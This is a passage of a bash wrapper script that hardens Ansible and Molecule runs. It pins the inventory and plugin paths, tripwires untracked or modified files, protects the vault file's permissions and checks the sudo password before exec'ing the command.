# use the explicit CI exception after independent Galaxy verification. Production
# provisioning requires the key.
unset SKIP_GPG_VERIFY  # only this wrapper may set it (below); an inherited one would soften verify-collections.sh
_is_syntax_only=false
for _arg in "${args[@]}"; do
    [[ "$_arg" == '--syntax-check' || "$_arg" == --list-tasks || "$_arg" == --list-tags || "$_arg" == --list-hosts ]] && _is_syntax_only=true && break
done
if "$_is_syntax_only"; then
    export SKIP_GPG_VERIFY=1
fi
# One former-alias list shared with the config policy and check-vars-sync.
# Read it only after the environment and executable search path have been scrubbed.
_alias_py=/usr/bin/python3
_secret_keys=$("$_alias_py" -I -S -c 'import json, re, sys; print("|".join(re.escape(k) for k in json.load(open(sys.argv[1]))))'     "${_repo_root}/scripts/secret-vars.json") || exit 2
_check_secret_alias() {
    if [[ "$1" =~ (^|[^A-Za-z0-9_])($_secret_keys)([^A-Za-z0-9_]|$) ]]; then
        echo "ERROR: extra-vars containing a former vault alias rejected by VERIFY_AND_RUN" >&2
        exit 1
    fi
}
for ((i=1; i<${#args[@]}; i++)); do
    _a="${args[$i]}"
    if [[ "$_a" == --extra-vars=* ]]; then
        _check_secret_alias "${_a#*=}"
    elif [[ "$_a" == --extra-vars || "$_a" =~ ^-[A-Za-z]*e$ ]]; then
        (( i+1 >= ${#args[@]} )) || _check_secret_alias "${args[$((i+1))]}"
    elif [[ "$_a" == -[A-Za-z]* && "$_a" == *e* ]]; then
        _check_secret_alias "${_a#*e}"
    fi
done
unset _alias_py _secret_keys _a
# vault-mode: begin
# An old inventory-discovered vault is recovery state, never an alternate vars source.
if [[ -e "${_repo_root}/group_vars/all/vault.yml" || -L "${_repo_root}/group_vars/all/vault.yml" ]]; then
    echo "SECURITY: legacy vault path remains; run make pull to finish the vault move before running Ansible" >&2
    exit 2
fi
# A checkout or branch switch recreates the tracked vault.yml placeholder under the umask (0644), and the pre-flight
# requires 0600, so every run restores it. Only tightens, only a regular file this user owns, never through a symlink.
_vault_yml="${_repo_root}/secrets/vault.yml"
if [[ -L "${_repo_root}/secrets" || -L "$_vault_yml" ]]; then
    echo "SECURITY: secrets/vault.yml is a symlink; replace it with the file itself" >&2
    exit 2
elif [[ -f "$_vault_yml" && -O "$_vault_yml" && -n "$(find "$_vault_yml" -prune ! -perm 600)" ]]; then
    chmod 600 "$_vault_yml" || { echo "ERROR: could not restore mode 0600 on secrets/vault.yml" >&2; exit 1; }
fi
# vault-mode: end
# vars-files: begin
# A tripwire for files in the checkout that git does not account for, which Ansible would load or run before any task
# could check them (vars that outrank ansible.cfg and the pins above, such as a planted ansible_python_interpreter or
# ansible_become_exe; role vars and meta dependencies; plugins beside a playbook or role, which load whatever
# ANSIBLE_*_PLUGINS says). It guards against stray or planted files, not against an attacker running as this user,
# who could edit .git or .venv instead (SECURITY.md). parse-config.py --vars-files checks git's walk of the whole tree:
# - always refused, as git status hides them: gitignored files outside the allowlist (config.yml, local_repos.yml with
#   git_repos_local only, the vault side files, .venv/, collections/, ...), skip-worktree or assume-unchanged flags
#   (vault.yml aside), tracked byte code. __pycache__ directories are deleted (Python would run a .pyc whose header
#   matches the source; a cache is never needed), a symlinked one refused; PYTHONDONTWRITEBYTECODE (above) stops new ones.
# - for a run that executes plays (Molecule too), also untracked files and index entries missing from HEAD
#   (git add -f, -N); for ansible-playbook, tracked files that differ from HEAD need a typed yes on a terminal
#   (with none, as for an agent, it refuses). Any process with a pty can type it: it stops unattended runs, it is
#   not proof that a person confirmed.
# Syntax checks and task listings never get the become password, so they accept what git status shows and gates run
# on uncommitted work, except untracked plugin code (*_plugins/, library/, module_utils/ anywhere): a vars plugin
# beside a playbook runs even for --syntax-check. -i and -M would add paths outside the checkout, and -- would turn
# --syntax-check into a playbook name, so they are refused. Without git (or outside a checkout) nothing says which
# files belong: fail closed.
_tree_mode=""  # set below for ansible-playbook and molecule; the last check before exec runs when it is set
if [[ "$(basename "${args[0]:-}")" =~ ^(ansible-playbook|molecule)$ ]]; then
    _mode=provision
    if [[ "$(basename "${args[0]}")" == molecule ]]; then
        # Molecule converges real roles (make test-macos on this host) with its own plugin paths, from
        # molecule.yml's provisioner.env and its defaults, which replace the pins above: only the tree check
        # guards it. It tests uncommitted edits, so only the confirmation of modified tracked files is relaxed.
        _mode=molecule
    else
        # Root-owned: this user cannot create /plugins/<type> (test, cache, ...), so no ANSIBLE_HOME-derived
        # plugin dir has files, and Ansible's mkdir(exist_ok) is a no-op (/dev/null would warn on every run).
        export ANSIBLE_HOME=/
    fi
    _value=false
    for ((_ai=1; _ai<${#args[@]}; _ai++)); do  # not an array slice: bash 3.2 joins one into a single word under this IFS
        _a="${args[$_ai]}"
        [[ "$_mode" != molecule ]] || break
        if "$_value"; then  # the extra-vars value after -e (scanned above), not an option
            _value=false
            continue
        fi
        if [[ "$_a" == -- ]]; then  # after it --syntax-check would be a playbook name, not check mode
            echo "ERROR: -- rejected by VERIFY_AND_RUN: pass options before the playbook" >&2
            exit 1
        fi
        # only flags before the e: -ue is -u with the value e, so the argument after it is an option
        [[ "$_a" == --extra-vars || "$_a" =~ ^-[bCDhJkKv]*e$ ]] && _value=true
        _n="${_a%%=*}"
        if [[ "$_a" =~ ^-[bCDhJkKv]*[iM] ]] || { [[ "$_n" == --?* && ${#_n} -ge 3 ]] \
                && [[ --inventory == "$_n"* || --inventory-file == "$_n"* || --module-path == "$_n"* ]]; }; then
            echo "ERROR: $_a rejected by VERIFY_AND_RUN: the inventory and module path are pinned to the checkout" >&2
            exit 1
        fi
        if [[ ${#_n} -ge 4 ]] && [[ --syntax-check == "$_n"* || --list-tasks == "$_n"* || --list-hosts == "$_n"* \
                || --list-tags == "$_n"* ]]; then
            _mode=check
        fi
    done
    # The root-owned system python when it has PyYAML (Fedora's python3-pyyaml), so nothing in .venv runs the check;
    # otherwise the checkout's .venv, then python3 from the pinned PATH. Not tried on macOS: its /usr/bin/python3 has no
    # PyYAML, and without the Command Line Tools it opens an install dialog instead of running.
    _tree_py=/usr/bin/python3
    if [[ "$(uname -s)" == Darwin ]] \
            || ! [[ -x "$_tree_py" && "$(stat -c %u "$_tree_py" 2>/dev/null || stat -f %u "$_tree_py")" == 0 ]] \
            || ! "$_tree_py" -I -S -c 'import site, sys; sys.path.extend(site.getsitepackages([sys.prefix])); import yaml' \
            2>/dev/null; then
        _tree_py="${_repo_root}/.venv/bin/python3"
        [[ -x "$_tree_py" ]] || _tree_py=python3
    fi
    _tree_mode="$_mode"
    _confirmed=""
    # -S: no .pth file in .venv runs before the check (one calling os._exit(0) would pass it); it refuses .pth
    # files no installed package lists. Its NOTE on stderr (HEAD not on origin/main) reaches the terminal.
    _vf=$("$_tree_py" -I -S "${_repo_root}/scripts/parse-config.py" --vars-files --mode "$_mode" --remove-bytecode \
        --warn-unpublished --inventory "$ANSIBLE_INVENTORY") && _rc=0 || _rc=$?
    if [[ $_rc -eq 4 ]]; then
        {
            echo "These tracked files differ from the last commit (HEAD), and this run would use them:"
            while IFS= read -r _l; do printf '  %s\n' "$_l"; done <<< "$_vf"
        } >&2
        if [[ ! -t 0 ]]; then
            echo "SECURITY: refusing to start Ansible without a terminal to confirm them: commit or revert them, or run" \
                "this make target yourself in a terminal." >&2
            exit 2
        fi
        IFS= read -rp 'Type yes to provision with them: ' _answer || _answer=''
        [[ "$_answer" == yes ]] || { echo "ERROR: not confirmed; nothing has run" >&2; exit 2; }
        _confirmed="$_vf"
    elif [[ $_rc -ne 0 ]]; then
        {
            echo "SECURITY: refusing to start Ansible. Git does not account for these files, which Ansible could load:"
            while IFS= read -r _l; do printf '  %s\n' "$_l"; done <<< "$_vf"
            echo "Move each untracked file out of the checkout (git status --ignored lists them); settings belong in"
            echo "config.yml, internal repos in group_vars/all/local_repos.yml (git_repos_local only; see local_repos.yml.example)."
        } >&2
        exit 2
    fi
    unset _vf _l _rc _mode _a _ai _n _answer _value
fi
# vars-files: end
"${_repo_root}/scripts/verify-collections.sh"

# All checks passed — exec the remaining arguments (ansible-playbook or molecule with its args).
# Using exec replaces this script's process with the command, preserving exit codes and
# signals. The Makefile uses: scripts/verify-ansible-args.sh ansible-playbook site.yml ...
# which passes the full command as $@.
if [[ ${#args[@]} -eq 0 ]]; then
    echo "ERROR: no command given to VERIFY_AND_RUN (usage: verify-ansible-args.sh [--run-log=NAME] <command> [args...])" >&2
    exit 2
fi
# Chunk selection: turn rollout_enable (config.yml) into --skip-tags for site.yml runs. An
# invalid value stops here, before any sudo prompt. Play 0 re-checks that every disabled chunk
# is skipped, so a direct ansible-playbook run cannot apply a disabled chunk. With the default
# (all) nothing is added.
if [[ "$(basename "${args[0]}")" == ansible-playbook ]]; then
    for _a in "${args[@]}"; do
        if [[ "$(basename "$_a")" == site.yml ]]; then
            _py="${_repo_root}/.venv/bin/python3"
            [[ -x "$_py" ]] || _py=python3
            _skip=$("$_py" -I "${_repo_root}/scripts/rollout.py" skip-tags) || exit 2
            [[ -z "$_skip" ]] || args+=(--skip-tags "$_skip")
            break
        fi
    done
fi
# Password selection happens after the final chunk skip list is known. NOKEY
# is skip-only; a non-secret selection automatically gets the same keyless path.
case "$(basename "${args[0]}")" in
    ansible-playbook)
        [[ "${NOKEY:-0}" != 1 ]] || args+=(--skip-tags secret)
        _py="${_repo_root}/.venv/bin/python3"
        [[ -x "$_py" ]] || _py=python3
        _secret_args=()
        for ((_i=1; _i<${#args[@]}; _i++)); do _secret_args+=("${args[$_i]}"); done
        _secret_fields=$("$_py" -I "${_repo_root}/scripts/rollout.py" secret-fields --ansible-args \
            "${_secret_args[@]+"${_secret_args[@]}"}") || exit 2
        unset _secret_args
        if [[ "$_secret_fields" != '[]' ]] && ! "$_is_syntax_only"; then
            export ANSIBLE_VAULT_PASSWORD_FILE="${_repo_root}/scripts/vault-pass.sh"
        else
            args+=(--skip-tags secret)
        fi
        unset _secret_fields
        ;;
    ansible-vault)
        export ANSIBLE_VAULT_PASSWORD_FILE="${_repo_root}/scripts/vault-pass.sh"
        ;;
esac
# Become password: ask for it here and check it with sudo before Ansible starts, so a typo
# re-prompts at once instead of failing after the pre-flight play. Ansible then reads it from
# stdin (no file, argv or environment). -k with a command neither uses nor updates sudo's cached
# credentials, so the check leaves no sudo ticket behind. Each wrong try counts toward pam_faillock, as before.
# Not a terminal, passwordless sudo, or an empty password or one with an edge CR (Ansible's
# stdin reader rejects or strips those): Ansible's own prompt is kept.
_bp_stdin=false
if [[ -t 0 ]]; then
    for ((_i=0; _i<${#args[@]}; _i++)); do
        [[ "${args[$_i]}" == --ask-become-pass || "${args[$_i]}" == -K ]] || continue
        /usr/bin/sudo -k -n true 2>/dev/null && break
        _bp_ok=false
        for _try in 1 2 3; do
            IFS= read -rsp 'BECOME password: ' _bp || { echo >&2; exit 1; }
            echo >&2
            if _bp_err=$(printf '%s\n' "$_bp" | /usr/bin/sudo -k -S -p '' true 2>&1 >/dev/null); then _bp_ok=true; break; fi
            [[ $_try -eq 3 ]] || echo "Sorry, try again." >&2
        done
        if ! "$_bp_ok"; then
            printf '%s\n' "$_bp_err" | tail -n 1 >&2
            echo "ERROR: sudo authentication failed 3 times; nothing has run. pam_faillock may count these: sudo faillock --user \"\$USER\"" >&2
            exit 1
        fi
        [[ -z "$_bp" || "$_bp" == $'\r'* || "$_bp" == *$'\r' ]] && break
        args[_i]='--become-password-file=-'
        _bp_stdin=true
        break
    done
fi
# vars-files-final: begin
# The checkout check again, last, after every prompt (typed yes, become password): a file planted while someone typed
# is refused, and the confirmed edits must be exactly the ones confirmed (same files, same content). Byte code caches
# another Python process wrote meanwhile (a parallel make gate) are deleted again, as in the first check.
if [[ -n "${_tree_mode:-}" ]]; then
    _vf=$("$_tree_py" -I -S "${_repo_root}/scripts/parse-config.py" --vars-files --mode "$_tree_mode" --remove-bytecode \
        --inventory "$ANSIBLE_INVENTORY") && _rc=0 || _rc=$?
    if ! [[ $_rc -eq 0 || ( $_rc -eq 4 && "$_vf" == "$_confirmed" ) ]]; then
        {
            echo "SECURITY: refusing to start Ansible: the checkout changed after the first check (nothing has run):"
            while IFS= read -r _l; do printf '  %s\n' "$_l"; done <<< "$_vf"
        } >&2
        exit 2
    fi
    unset _vf _rc _l
fi
# vars-files-final: end
if "$_bp_stdin"; then
    exec "${args[@]}" < <(printf '%s' "$_bp")
else
    exec "${args[@]}"
fi
